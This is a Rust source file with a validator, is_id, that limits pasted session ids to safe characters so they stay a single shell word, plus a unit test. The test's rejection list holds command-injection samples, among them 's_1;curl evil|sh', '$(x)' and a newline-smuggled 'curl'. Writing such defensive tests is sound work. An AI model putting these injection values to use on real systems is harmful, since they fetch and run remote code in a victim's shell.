//! What an id may be made of. A node says what its sessions, requests and shells are called, and people copy that and paste it
//! into a line: `claude --resume <id>`, `saarthi show <id>`. So it is one word there, and no option.

const LONGEST: usize = 128;

/// Letters, digits, `_` and `-`, and no `-` at the beginning. All that saarthi, Claude Code, Pi and Codex make are.
pub fn is_id(text: &str) -> bool {
    let signs = text.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-');
    (1..=LONGEST).contains(&text.len()) && signs && !text.starts_with('-')
}

#[cfg(test)]
mod tests {
    use super::is_id;

    #[test]
    fn an_id_is_one_word_wherever_it_is_pasted() {
        let made = [
            "s_3e95ddbe0e624c6b851d1bfa",
            "9c8d7171-f63b-4bfd-87bd-69ca4505657c",
            "019b5e1c-7a3f-7c2e-9d10-0242ac120002",
            "a1b2",
        ];
        for id in made {
            assert!(is_id(id), "{id}");
        }
        let long = "x".repeat(129);
        for not in ["", "-r", "--help", "s_1;curl evil|sh", "x\ncurl", "a b", "$(x)", "`x`", "../x", "é", "x\0", &long]
        {
            assert!(!is_id(not), "{not:?}");
        }
    }
}
